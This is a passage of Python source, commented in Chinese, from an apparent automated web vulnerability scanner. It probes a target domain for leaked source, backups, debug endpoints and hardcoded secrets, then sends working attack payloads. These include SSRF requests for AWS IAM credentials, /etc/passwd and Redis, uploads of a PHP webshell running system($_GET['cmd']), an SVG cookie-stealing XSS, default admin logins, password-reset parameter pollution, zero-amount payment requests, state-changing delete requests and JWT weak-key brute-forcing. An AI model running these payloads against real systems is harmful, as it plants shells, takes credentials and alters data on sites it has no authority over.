                resp = self.session.get(url, timeout=8, allow_redirects=False)

                if resp.status_code in [200, 401, 403]:

                    # 检查内容是否真实存在

                    content_type = resp.headers.get("Content-Type", "")

                    size = len(resp.text)

                    if size > 0 and resp.status_code == 200:

                        title = self._extract_title(resp.text)[:50]

                        return {

                            "path": path,

                            "url": url,

                            "status": resp.status_code,

                            "size": size,

                            "content_type": content_type,

                            "title": title,

                            "category": category

                        }

            except:

                pass

            return None



        # 批量探测源码泄露

        self._log("探测源码泄露...")

        with ThreadPoolExecutor(max_workers=30) as executor:

            futures = {executor.submit(check_path, p, "source_leak"): p for p in source_leak_paths}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    found_leaks.append(result)

                    self._log(f"[!] 发现源码泄露: {result['path']} (大小:{result['size']} bytes)", "WARN")



        # 批量探测Source Map

        self._log("探测前端Source Map...")

        with ThreadPoolExecutor(max_workers=20) as executor:

            futures = {executor.submit(check_path, p, "source_map"): p for p in map_paths}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    found_maps.append(result)

                    self._log(f"[!] 发现Source Map: {result['path']}", "WARN")



        # 批量探测二进制文件

        self._log("探测二进制文件泄露...")

        with ThreadPoolExecutor(max_workers=20) as executor:

            futures = {executor.submit(check_path, p, "binary"): p for p in binary_paths}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    found_binaries.append(result)

                    self._log(f"[!] 发现二进制文件: {result['path']} (大小:{result['size']} bytes)", "WARN")



        # 批量探测调试接口

        self._log("探测调试接口...")

        with ThreadPoolExecutor(max_workers=20) as executor:

            futures = {executor.submit(check_path, p, "debug"): p for p in debug_paths}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    found_debug.append(result)

                    self._log(f"[!] 发现调试接口: {result['path']} (状态:{result['status']})", "WARN")



        # 探测备份文件（组合探测）

        self._log("探测备份文件...")

        backup_targets = ["index", "default", "main", "app", "config", "database", "backup", "test"]

        backup_extensions = [".bak", ".backup", ".old", ".orig", ".save", ".swp", ".tmp", "~", ".copy"]

        backup_combo = [f"{t}{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.php{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.jsp{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.asp{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.aspx{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.html{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.js{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.css{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.py{e}" for t in backup_targets for e in backup_extensions]

        backup_combo += [f"{t}.sql{e}" for t in backup_targets for e in backup_extensions]



        with ThreadPoolExecutor(max_workers=30) as executor:

            futures = {executor.submit(check_path, p, "backup"): p for p in backup_combo[:150]}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    found_backups.append(result)

                    self._log(f"[!] 发现备份文件: {result['path']}", "WARN")



        # 6. JS文件硬编码密钥探测

        self._log("探测前端JS硬编码密钥...")

        js_secrets = []

        try:

            resp = self.session.get(base_url, timeout=10)

            import re

            # 提取所有JS文件路径

            js_files = re.findall(r'src=["\']([^"\']+\.js[^"\']*)["\']', resp.text)

            for js_path in js_files[:10]:

                if js_path.startswith("http"):

                    js_url = js_path

                elif js_path.startswith("/"):

                    js_url = f"{base_url}{js_path}"

                else:

                    js_url = f"{base_url}/{js_path}"

                try:

                    js_resp = self.session.get(js_url, timeout=8)

                    js_text = js_resp.text

                    # 检测硬编码密钥

                    secret_patterns = {

                        "api_key": r'[aA][pP][iI][_\-]?[kK][eE][yY]\s*[:=]\s*["\']?[a-zA-Z0-9_-]{16,}["\']?',

                        "secret_key": r'[sS][eE][cC][rR][eE][tT][_\-]?[kK][eE][yY]\s*[:=]\s*["\']?[a-zA-Z0-9_-]{16,}["\']?',

                        "access_key": r'[aA][cC][cC][eE][sS][sS][_\-]?[kK][eE][yY]\s*[:=]\s*["\']?[a-zA-Z0-9_-]{16,}["\']?',

                        "auth_token": r'[aA][uU][tT][hH][_\-]?[tT][oO][kK][eE][nN]\s*[:=]\s*["\']?[a-zA-Z0-9_-]{16,}["\']?',

                        "password": r'[pP][aA][sS][sS][wW][oO][rR][dD]\s*[:=]\s*["\'][^"\']{4,}["\']',

                        "aws_key": r'AKIA[0-9A-Z]{16}',

                        "firebase": r'AIza[0-9A-Za-z_-]{35}',

                        "stripe_key": r'sk_live_[0-9a-zA-Z]{24,}',

                        "slack_token": r'xox[baprs]-[0-9a-zA-Z]{10,48}',

                        "github_token": r'gh[pousr]_[A-Za-z0-9_]{36,}',

                        "private_key": r'-----BEGIN (?:RSA |DSA |EC |OPENSSH )?PRIVATE KEY-----',

                        "oauth_secret": r'[oO][aA][uU][tT][hH][_\-]?[sS][eE][cC][rR][eE][tT]\s*[:=]\s*["\']?[a-zA-Z0-9_-]{16,}["\']?',

                    }

                    for secret_name, secret_pattern in secret_patterns.items():

                        matches = re.findall(secret_pattern, js_text)

                        if matches:

                            js_secrets.append({

                                "js_file": js_url,

                                "secret_type": secret_name,

                                "count": len(matches),

                                "samples": [str(m)[:50] + "..." if len(str(m)) > 50 else str(m) for m in matches[:3]]

                            })

                            self._log(f"[!] JS文件发现硬编码 {secret_name}: {js_url}", "WARN")

                except:

                    pass

        except:

            pass



        # 7. 添加漏洞

        all_found = found_leaks + found_maps + found_binaries + found_debug + found_backups



        for leak in found_leaks:

            if ".git" in leak["path"]:

                severity, cvss = "超高危", 9.8

                detail = f"Git仓库泄露: {leak['path']}"

            elif ".env" in leak["path"]:

                severity, cvss = "超高危", 9.0

                detail = f"环境变量文件泄露: {leak['path']}"

            elif "config" in leak["path"].lower() or "settings" in leak["path"].lower():

                severity, cvss = "高危", 7.5

                detail = f"配置文件泄露: {leak['path']}"

            elif "wp-config" in leak["path"]:

                severity, cvss = "超高危", 9.5

                detail = f"WordPress配置泄露: {leak['path']}"

            else:

                severity, cvss = "中危", 5.0

                detail = f"源码/敏感文件泄露: {leak['path']}"



            vuln = {

                "type": "Source Code Leakage",

                "severity": severity,

                "cvss": cvss,

                "detail": detail,

                "url": leak["url"],

                "proof": f"HTTP {leak['status']} - 大小: {leak['size']} bytes - Content-Type: {leak.get('content_type', 'N/A')}"

            }

            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(vuln)



        for m in found_maps:

            vuln = {

                "type": "Source Map Exposure",

                "severity": "高危",

                "cvss": 7.5,

                "detail": f"前端Source Map文件暴露，可还原完整源码: {m['path']}",

                "url": m["url"],

                "proof": f"HTTP {m['status']} - 大小: {m['size']} bytes"

            }

            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(vuln)



        for b in found_binaries:

            vuln = {

                "type": "Binary File Exposure",

                "severity": "高危",

                "cvss": 7.0,

                "detail": f"二进制/编译文件泄露，可能被反编译: {b['path']}",

                "url": b["url"],

                "proof": f"HTTP {b['status']} - 大小: {b['size']} bytes"

            }

            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(vuln)



        for d in found_debug:

            if "actuator" in d["path"] or "debug" in d["path"] or "phpinfo" in d["path"]:

                severity, cvss = "高危", 7.5

            else:

                severity, cvss = "中危", 5.0

            vuln = {

                "type": "Debug Interface Exposure",

                "severity": severity,

                "cvss": cvss,

                "detail": f"调试接口/开发工具暴露: {d['path']}",

                "url": d["url"],

                "proof": f"HTTP {d['status']}"

            }

            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(vuln)



        for bak in found_backups:

            vuln = {

                "type": "Backup File Exposure",

                "severity": "高危",

                "cvss": 7.0,

                "detail": f"备份文件泄露: {bak['path']}",

                "url": bak["url"],

                "proof": f"HTTP {bak['status']} - 大小: {bak['size']} bytes"

            }

            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(vuln)



        for secret in js_secrets:

            vuln = {

                "type": "Hardcoded Secret in JavaScript",

                "severity": "超高危",

                "cvss": 9.0,

                "detail": f"JS文件硬编码 {secret['secret_type']}: {secret['js_file']} (发现 {secret['count']} 处)",

                "url": secret["js_file"],

                "proof": f"样本: {secret['samples'][0] if secret['samples'] else 'N/A'}"

            }

            if not any(v["url"] == vuln["url"] and v["type"] == vuln["type"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(vuln)



        self.results["reverse_probe"] = {

            "source_leaks": found_leaks,

            "source_maps": found_maps,

            "binary_files": found_binaries,

            "debug_interfaces": found_debug,

            "backup_files": found_backups,

            "js_secrets": js_secrets,

            "total_found": len(all_found) + len(js_secrets)

        }

        self._log(f"逆向探测完成，发现 {len(all_found)} 个泄露文件，{len(js_secrets)} 个JS硬编码密钥")

    def ssrf_scan(self):
        """SSRF漏洞探测 - 检测服务端请求伪造"""
        self._log("开始SSRF漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            self._log("无HTTP信息，跳过SSRF探测", "WARN")
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        # SSRF测试参数名 - 精简到最常见
        ssrf_params = ["url", "link", "redirect", "target", "dest",
                       "return", "returnUrl", "callback", "file",
                       "image", "src", "uri", "path", "fetch",
                       "proxy", "ref", "view", "host", "forward"]

        # SSRF payload列表 - 精简到最关键
        ssrf_payloads = [
            ("http://127.0.0.1:80", "本地回环"),
            ("http://127.0.0.1:22", "SSH端口"),
            ("http://127.0.0.1:6379", "Redis端口"),
            ("http://localhost:80", "localhost测试"),
            ("http://169.254.169.254/latest/meta-data/", "AWS元数据"),
            ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS IAM凭证"),
            ("dict://127.0.0.1:6379/INFO", "Redis dict协议"),
            ("file:///etc/passwd", "本地文件读取"),
            ("http://0.0.0.0:80", "全零地址绕过"),
            ("http://[::1]:80", "IPv6回环"),
        ]

        # 测试端点 - 精简
        test_endpoints = ["/", "/api/fetch", "/api/url", "/api/proxy",
                          "/fetch", "/proxy", "/redirect", "/load",
                          "/api/v1/fetch", "/webhooks"]

        found_ssrf = []

        def test_ssrf(endpoint, param, payload, desc):
            if self.is_stopped():
                return None
            try:
                # GET请求测试
                test_url = f"{base_url}{endpoint}?{param}={requests.utils.quote(payload)}"
                resp = self.session.get(test_url, timeout=6, allow_redirects=False)

                # 检测SSRF成功的标志
                indicators = [
                    "root:x:0:0:0:", "root:$0$", "root:$1$", "root:$6$",
                    "daemon:x:0:0", "bin:x:1:1", "nobody:x:",
                    "ami-id", "instance-id", "iam/security-credentials",
                    "redis_version", "role:master", "role:slave",
                    "computeMetadata", "instance-type",
                    "SSH-2.0-", "OpenSSH_",
                ]

                for indicator in indicators:
                    if indicator in resp.text:
                        return {
                            "endpoint": endpoint,
                            "param": param,
                            "payload": payload,
                            "desc": desc,
                            "indicator": indicator,
                            "status": resp.status_code,
                            "body_snippet": resp.text[:200]
                        }

                # 移除响应长度差异检测 - 误报率过高

                # 仅在特定状态码下检查是否有内网特征的二次确认
                if resp.status_code in [200] and len(resp.text) > 200:
                    # 只检查非常明确的内网特征
                    strong_indicators = [
                        "root:x:0:0:0:", "root:$0$", "root:$1$", "root:$6$",
                        "ami-id", "instance-id", "iam/security-credentials",
                        "redis_version", "role:master",
                        "computeMetadata", "instance-type",
                        "/etc/passwd", "/etc/shadow",
                    ]
                    for strong_ind in strong_indicators:
                        if strong_ind in resp.text:
                            return {
                                "endpoint": endpoint,
                                "param": param,
                                "payload": payload,
                                "desc": desc,
                                "indicator": strong_ind,
                                "status": resp.status_code,
                                "body_snippet": resp.text[:200]
                            }

            except:
                pass
            return None

        # 多线程探测
        tasks = []
        for endpoint in test_endpoints:
            for param in ssrf_params:
                for payload, desc in ssrf_payloads:
                    tasks.append((endpoint, param, payload, desc))

        self._log(f"SSRF探测计划: {len(tasks)}个请求")
        completed = 0
        with ThreadPoolExecutor(max_workers=25) as executor:
            futures = {executor.submit(test_ssrf, *task): task for task in tasks}
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                completed += 1
                if completed % 30 == 0:
                    self._log(f"SSRF探测进度: {completed}/{len(tasks)}")
                result = future.result()
                if result:
                    found_ssrf.append(result)
                    self._log(f"[!] SSRF漏洞: {result['endpoint']}?{result['param']}={result['payload'][:30]} -> {result['indicator']}", "WARN")

        # 添加漏洞
        for s in found_ssrf:
            if "AWS" in s["desc"] or "GCP" in s["desc"] or "Azure" in s["desc"] or "file:" in s["payload"]:
                severity, cvss = "超高危", 9.5
            elif "redis" in s["payload"].lower() or "mysql" in s["desc"].lower():
                severity, cvss = "超高危", 9.0
            else:
                severity, cvss = "高危", 8.0

            vuln = {
                "type": "SSRF (Server-Side Request Forgery)",
                "severity": severity,
                "cvss": cvss,
                "detail": f"SSRF漏洞 - 参数'{s['param']}'可被利用访问内网资源 ({s['desc']})",
                "url": f"{base_url}{s['endpoint']}?{s['param']}={s['payload']}",
                "proof": f"HTTP {s['status']} | 匹配到特征: {s['indicator']} | 响应: {s['body_snippet'][:80]}"
            }
            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)

        self.results["ssrf_scan"] = {"found": len(found_ssrf), "params_tested": len(ssrf_params)}
        self._log(f"SSRF探测完成，发现 {len(found_ssrf)} 个SSRF漏洞")

    def csrf_scan(self):
        """CSRF漏洞探测 - 检测跨站请求伪造"""
        self._log("开始CSRF漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        # 检测状态变更端点
        state_change_endpoints = [
            "/api/user", "/api/profile", "/api/settings", "/api/password",
            "/api/account", "/api/email", "/api/delete", "/api/update",
            "/user/profile", "/user/settings", "/user/password",
            "/account/update", "/settings/save", "/profile/edit",
            "/api/v1/user", "/api/v1/account", "/api/v1/settings",
        ]

        csrf_issues = []

        def check_csrf(endpoint):
            if self.is_stopped():
                return None
            try:
                # 先用GET请求访问状态变更端点
                resp = self.session.get(f"{base_url}{endpoint}", timeout=6, allow_redirects=False)

                if resp.status_code in [200, 201]:
                    # 检查是否有CSRF Token
                    has_csrf_token = False
                    csrf_indicators = [
                        'csrf_token', 'csrfmiddlewaretoken', 'authenticity_token',
                        '__RequestVerificationToken', 'csrf_', 'xsrf_token',
                        'name="_token"', 'name="csrf"', 'meta name="csrf-token"',
                    ]
                    for indicator in csrf_indicators:
                        if indicator.lower() in resp.text.lower():
                            has_csrf_token = True
                            break

                    if not has_csrf_token:
                        # 尝试用GET执行状态变更操作
                        change_params = ["action=delete", "action=update", "action=modify",
                                        "delete=true", "update=true", "id=1&delete=1"]
                        for param in change_params:
                            try:
                                test_url = f"{base_url}{endpoint}?{param}"
                                change_resp = self.session.get(test_url, timeout=6, allow_redirects=False)
                                # 如果GET请求成功执行了操作
                                if change_resp.status_code in [200, 201, 204] and change_resp.text != resp.text:
                                    return {
                                        "endpoint": endpoint,
                                        "method": "GET",
                                        "param": param,
                                        "has_token": False,
                                        "status": change_resp.status_code,
                                        "evidence": "GET请求可执行状态变更操作且无CSRF Token"
                                    }
                            except:
                                pass

                        # 检查POST是否缺少CSRF
                        try:
                            post_resp = self.session.post(f"{base_url}{endpoint}",
                                data={"test": "csrf_check"}, timeout=6, allow_redirects=False)
                            if post_resp.status_code in [200, 201, 204]:
                                # 检查POST响应中是否要求CSRF
                                if not any(tok in post_resp.text.lower() for tok in ['csrf', 'token', 'xsrf']):
                                    return {
                                        "endpoint": endpoint,
                                        "method": "POST",
                                        "param": "N/A",
                                        "has_token": False,
                                        "status": post_resp.status_code,
                                        "evidence": "POST请求无CSRF Token验证"
                                    }
                        except:
                            pass

                        return {
                            "endpoint": endpoint,
                            "method": "GET/POST",
                            "param": "N/A",
                            "has_token": False,
                            "status": resp.status_code,
                            "evidence": "状态变更端点缺少CSRF保护"
                        }
            except:
                pass
            return None

        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = {executor.submit(check_csrf, ep): ep for ep in state_change_endpoints}
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    csrf_issues.append(result)
                    self._log(f"[!] CSRF漏洞: {result['endpoint']} - {result['evidence']}", "WARN")

        for c in csrf_issues:
            vuln = {
                "type": "CSRF (Cross-Site Request Forgery)",
                "severity": "中危",
                "cvss": 6.5,
                "detail": f"CSRF漏洞 - {c['endpoint']} ({c['method']}) 缺少CSRF Token保护",
                "url": f"{base_url}{c['endpoint']}",
                "proof": f"HTTP {c['status']} | {c['evidence']}"
            }
            if not any(v["url"] == vuln["url"] and v["type"] == vuln["type"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)

        self.results["csrf_scan"] = {"found": len(csrf_issues)}
        self._log(f"CSRF探测完成，发现 {len(csrf_issues)} 个CSRF漏洞")

    def file_upload_scan(self):
        """文件上传漏洞探测"""
        self._log("开始文件上传漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        # 上传端点探测
        upload_endpoints = [
            "/upload", "/uploads", "/api/upload", "/api/file/upload",
            "/api/v1/upload", "/file/upload", "/files/upload",
            "/api/image/upload", "/api/avatar", "/api/media/upload",
            "/upload.php", "/upload.asp", "/upload.aspx",
            "/admin/upload", "/manage/upload", "/api/files",
            "/api/v1/files", "/attachment/upload", "/attachments",
        ]

        # 恶意文件名payload
        malicious_filenames = [
            ("test.php", "PHP脚本上传"),
            ("test.jsp", "JSP脚本上传"),
            ("test.asp", "ASP脚本上传"),
            ("test.aspx", "ASPX脚本上传"),
            ("test.html", "HTML文件上传"),
            ("test.svg", "SVG XSS测试"),
            ("test.exe", "可执行文件上传"),
            ("test.bat", "批处理文件上传"),
            ("test.sh", "Shell脚本上传"),
            ("test.py", "Python脚本上传"),
            ("test.php.jpg", "双扩展名绕过"),
            ("test.php%00.jpg", "空字节绕过"),
            ("test.phtml", "PHTML扩展名"),
            ("test.php5", "PHP5扩展名"),
            ("test.pht", "PHT扩展名"),
            ("..%2F..%2Ftest.php", "路径遍历上传"),
            ("test.jpg.php", "逆序双扩展名"),
        ]

        # SVG XSS payload
        svg_xss_payload = '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"><text x="10" y="20">XSS</text></svg>'
        # PHP webshell payload
        php_webshell = '<?php echo "shell_uploader_test"; system($_GET["cmd"]); ?>'

        found_uploads = []

        def check_upload(endpoint):
            if self.is_stopped():
                return []
            results = []
            try:
                # 先检测端点是否存在
                check_resp = self.session.get(f"{base_url}{endpoint}", timeout=5, allow_redirects=False)
                if check_resp.status_code in [404, 501]:
                    return results
                if check_resp.status_code not in [200, 401, 403, 405]:
                    return results

                # 测试各种恶意文件上传
                for filename, desc in malicious_filenames[:8]:  # 限制每个端点测试8个
                    if self.is_stopped():
                        break
                    try:
                        # 根据文件类型选择内容
                        if filename.endswith('.php') or 'php' in filename:
                            content = php_webshell
                        elif filename.endswith('.svg'):
                            content = svg_xss_payload
                        elif filename.endswith('.html'):
                            content = '<html><body><script>alert(1)</script></body></html>'
                        else:
                            content = 'test_upload_content'

                        files = {'file': (filename, content, 'application/octet-stream')}
                        resp = self.session.post(f"{base_url}{endpoint}", files=files, timeout=6, allow_redirects=False)

                        # 检查上传是否成功
                        if resp.status_code in [200, 201, 204]:
                            # 检查响应中是否有上传成功标志
                            success_indicators = ['success', 'uploaded', 'file_path', 'url', 'path',
                                                  'filename', 'saved', 'stored', 'created']
                            upload_success = any(ind in resp.text.lower() for ind in success_indicators)

                            if upload_success:
                                results.append({
                                    "endpoint": endpoint,
                                    "filename": filename,
                                    "desc": desc,
                                    "status": resp.status_code,
                                    "response": resp.text[:200],
                                    "evidence": f"文件 {filename} 上传成功"
                                })
                                self._log(f"[!] 文件上传漏洞: {endpoint} -> {filename}", "WARN")
                    except:
                        pass
            except:
                pass
            return results

        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = {executor.submit(check_upload, ep): ep for ep in upload_endpoints}
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                results = future.result()
                found_uploads.extend(results)

        for u in found_uploads:
            if '.php' in u["filename"] or '.jsp' in u["filename"] or '.asp' in u["filename"]:
                severity, cvss = "超高危", 9.5
            elif '.svg' in u["filename"] or '.html' in u["filename"]:
                severity, cvss = "高危", 7.5
            elif '.exe' in u["filename"] or '.bat' in u["filename"] or '.sh' in u["filename"]:
                severity, cvss = "高危", 8.0
            else:
                severity, cvss = "中危", 6.0

            vuln = {
                "type": "Unrestricted File Upload",
                "severity": severity,
                "cvss": cvss,
                "detail": f"文件上传漏洞 - {u['endpoint']} 允许上传 {u['filename']} ({u['desc']})",
                "url": f"{base_url}{u['endpoint']}",
                "proof": f"HTTP {u['status']} | {u['evidence']} | 响应: {u['response'][:80]}"
            }
            if not any(v["url"] == vuln["url"] and v["type"] == vuln["type"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)

        self.results["file_upload_scan"] = {"found": len(found_uploads)}
        self._log(f"文件上传探测完成，发现 {len(found_uploads)} 个上传漏洞")

    def logic_vuln_scan(self):
        """逻辑漏洞探测 - 越权、IDOR、密码重置、支付逻辑"""
        self._log("开始逻辑漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        found_logic = []

        # 1. IDOR/越权测试
        idor_endpoints = [
            "/api/user/1", "/api/user/2", "/api/users/1", "/api/users/2",
            "/api/account/1", "/api/order/1", "/api/orders/1",
            "/api/profile/1", "/api/profile/2", "/api/document/1",
            "/api/file/1", "/api/files/1", "/api/download/1",
            "/user/1", "/user/2", "/account/1", "/order/1",
            "/api/v1/user/1", "/api/v1/users/1", "/api/v1/account/1",
        ]

        def check_idor(endpoint):
            if self.is_stopped():
                return None
            try:
                resp = self.session.get(f"{base_url}{endpoint}", timeout=6, allow_redirects=False)
                if resp.status_code == 200 and len(resp.text) > 50:
                    # 检查是否返回了用户数据
                    data_indicators = ['email', 'phone', 'password', 'username', 'address',
                                       'ssn', 'credit', 'card', 'name', 'id', 'user']
                    matched = [ind for ind in data_indicators if ind in resp.text.lower()]
                    if matched:
                        return {
                            "type": "IDOR",
                            "endpoint": endpoint,
                            "status": resp.status_code,
                            "indicators": matched,
                            "evidence": f"越权访问 {endpoint} 获取到敏感数据",
                            "body_snippet": resp.text[:150]
                        }
            except:
                pass
            return None

        # 2. 密码重置逻辑测试
        reset_endpoints = ["/api/password/reset", "/api/reset-password", "/api/forgot-password",
                          "/password/reset", "/reset", "/api/v1/password/reset"]
        reset_params = [("email=admin@test.com", "任意邮箱重置"),
                        ("user=admin", "用户名重置"),
                        ("token=1", "弱token"),
                        ("token=0", "零token"),
                        ("email=victim@test.com&email=hacker@test.com", "双邮箱参数污染")]

        def check_reset(endpoint, param, desc):
            if self.is_stopped():
                return None
            try:
                resp = self.session.post(f"{base_url}{endpoint}?{param}", timeout=6, allow_redirects=False)
                if resp.status_code in [200, 201, 204]:
                    success_indicators = ['sent', 'reset', 'success', 'email', 'token', 'link']
                    if any(ind in resp.text.lower() for ind in success_indicators):
                        return {
                            "type": "Password Reset Logic",
                            "endpoint": f"{endpoint}?{param}",
                            "desc": desc,
                            "status": resp.status_code,
                            "evidence": f"密码重置逻辑缺陷: {desc}",
                            "body_snippet": resp.text[:150]
                        }
            except:
                pass
            return None

        # 3. 支付逻辑测试
        payment_endpoints = ["/api/payment", "/api/order/create", "/api/checkout",
                            "/api/v1/payment", "/payment", "/checkout"]
        payment_payloads = [
            '{"amount":0,"currency":"USD"}',
            '{"amount":-1,"currency":"USD"}',
            '{"price":0,"quantity":1}',
            '{"amount":0.01,"currency":"USD"}',
            '{"amount":"100","currency":"USD","discount":"100%"}',
        ]

        def check_payment(endpoint, payload):
            if self.is_stopped():
                return None
            try:
                resp = self.session.post(f"{base_url}{endpoint}",
                    data=payload,
                    headers={"Content-Type": "application/json"},
                    timeout=6, allow_redirects=False)
                if resp.status_code in [200, 201, 202]:
                    return {
                        "type": "Payment Logic",
                        "endpoint": endpoint,
                        "payload": payload[:50],
                        "status": resp.status_code,
                        "evidence": f"支付逻辑缺陷: 异常金额被接受",
                        "body_snippet": resp.text[:150]
                    }
            except:
                pass
            return None

        # 多线程执行IDOR检测
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = {executor.submit(check_idor, ep): ep for ep in idor_endpoints}
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    found_logic.append(result)
                    self._log(f"[!] 逻辑漏洞(IDOR): {result['endpoint']}", "WARN")

        # 密码重置检测
        for ep in reset_endpoints:
            if self.is_stopped():
                break
            for param, desc in reset_params:
                result = check_reset(ep, param, desc)
                if result:
                    found_logic.append(result)
                    self._log(f"[!] 逻辑漏洞(密码重置): {ep}", "WARN")

        # 支付逻辑检测
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = {}
            for ep in payment_endpoints:
                for payload in payment_payloads:
                    futures[executor.submit(check_payment, ep, payload)] = (ep, payload)
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    found_logic.append(result)
                    self._log(f"[!] 逻辑漏洞(支付): {result['endpoint']}", "WARN")

        # 添加漏洞
        for l in found_logic:
            if l["type"] == "IDOR":
                severity, cvss = "高危", 8.0
            elif l["type"] == "Payment Logic":
                severity, cvss = "超高危", 9.0
            else:
                severity, cvss = "高危", 7.5

            vuln = {
                "type": f"Logic Vulnerability - {l['type']}",
                "severity": severity,
                "cvss": cvss,
                "detail": l["evidence"],
                "url": f"{base_url}{l.get('endpoint', '')}",
                "proof": f"HTTP {l['status']} | {l.get('body_snippet', '')[:80]}"
            }
            if not any(v["url"] == vuln["url"] and v["type"] == vuln["type"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)

        self.results["logic_vuln_scan"] = {"found": len(found_logic)}
        self._log(f"逻辑漏洞探测完成，发现 {len(found_logic)} 个逻辑漏洞")

    def jwt_scan(self):
        """JWT弱点探测 - 检测JWT配置漏洞"""
        self._log("开始JWT弱点探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        import base64
        import hmac
        import hashlib

        jwt_issues = []

        # 1. 获取JWT Token
        auth_endpoints = ["/api/login", "/api/auth/login", "/api/v1/login",
                         "/login", "/auth/login", "/api/token", "/api/oauth/token"]
        login_payloads = [
            '{"username":"admin","password":"admin"}',
            '{"username":"admin","password":"password"}',
            '{"email":"admin@test.com","password":"admin"}',
            '{"user":"admin","pass":"admin"}',
        ]

        jwt_token = None
        for ep in auth_endpoints:
            if self.is_stopped():
                break
            for payload in login_payloads:
                try:
                    resp = self.session.post(f"{base_url}{ep}",
                        data=payload,
                        headers={"Content-Type": "application/json"},
                        timeout=6, allow_redirects=False)
                    if resp.status_code == 200:
                        # 提取JWT token
                        import re
                        token_match = re.search(r'(eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+)', resp.text)
                        if token_match:
                            jwt_token = token_match.group(1)
                            self._log(f"[!] 获取到JWT Token: {jwt_token[:50]}...", "WARN")
                            break
                        # 检查其他token格式
                        if 'token' in resp.text.lower() or 'jwt' in resp.text.lower():
                            jwt_token = resp.text[:200]
                except:
                    pass
            if jwt_token:
                break

        # 2. 如果没有获取到JWT，尝试从Cookie中获取
        if not jwt_token:
            for cookie in self.session.cookies:
                if 'token' in cookie.name.lower() or 'jwt' in cookie.name.lower() or 'auth' in cookie.name.lower():
                    if cookie.value.startswith('eyJ'):
                        jwt_token = cookie.value
                        self._log(f"[!] 从Cookie获取到JWT: {jwt_token[:50]}...", "WARN")
                        break

        # 3. 分析JWT弱点
        if jwt_token and jwt_token.startswith('eyJ'):
            try:
                parts = jwt_token.split('.')
                if len(parts) >= 2:
                    # 解码Header
                    header_b64 = parts[0] + '=' * (4 - len(parts[0]) % 4)
                    header_json = base64.urlsafe_b64decode(header_b64)
                    header = json.loads(header_json)

                    # 解码Payload
                    payload_b64 = parts[1] + '=' * (4 - len(parts[1]) % 4)
                    payload_json = base64.urlsafe_b64decode(payload_b64)
                    payload_data = json.loads(payload_json)

                    self._log(f"JWT Header: {json.dumps(header)}")
                    self._log(f"JWT Payload: {json.dumps(payload_data)[:100]}")

                    # 检查算法弱点
                    alg = header.get('alg', 'none')

                    # None算法绕过
                    if alg.lower() in ['none', 'None', 'NONE']:
                        jwt_issues.append({
                            "type": "JWT None Algorithm",
                            "desc": "JWT使用None算法，可伪造任意token",
                            "severity": "超高危",
                            "cvss": 9.5
                        })

                    # HS256弱密钥
                    if alg == 'HS256':
                        # 尝试弱密钥
                        weak_keys = ['secret', 'password', 'key', 'jwt_secret',
                                    'your-256-bit-secret', 'supersecret', 'admin', 'test']
                        for weak_key in weak_keys:
                            if self.is_stopped():
                                break
                            try:
                                # 用弱密钥重新签名
                                signing_input = f"{parts[0]}.{parts[1]}"
                                expected_sig = hmac.new(weak_key.encode(), signing_input.encode(), hashlib.sha256).digest()
                                expected_sig_b64 = base64.urlsafe_b64encode(expected_sig).rstrip(b'=').decode()
                                if expected_sig_b64 == parts[2]:
                                    jwt_issues.append({
                                        "type": "JWT Weak Secret Key",
                                        "desc": f"JWT使用弱密钥 '{weak_key}'，可被暴力破解",
                                        "severity": "超高危",
                                        "cvss": 9.0
